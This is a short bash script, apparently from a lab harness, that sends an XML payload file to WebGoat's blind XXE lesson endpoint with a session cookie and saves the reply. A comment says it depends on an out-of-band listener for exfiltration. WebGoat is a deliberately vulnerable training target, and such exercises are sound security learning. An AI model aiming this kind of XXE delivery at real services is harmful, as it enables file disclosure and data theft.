#!/usr/bin/env bash
set -euo pipefail
# Requires an authenticated WebGoat session cookie and a running harness
# --oob-local listener advertised at host.docker.internal:8888.
BASE="${BASE:-http://127.0.0.1:8080}"
: "${WEBGOAT_COOKIE:?set WEBGOAT_COOKIE to the authenticated WebGoat cookie}"
DIR="$(dirname "$0")"
curl -sS -X POST "$BASE/WebGoat/xxe/blind" \
  -H "Cookie: $WEBGOAT_COOKIE" \
  -H "Content-Type: application/xml" \
  --data-binary "@$DIR/payload.xml" | tee "$DIR/blind-response.json"
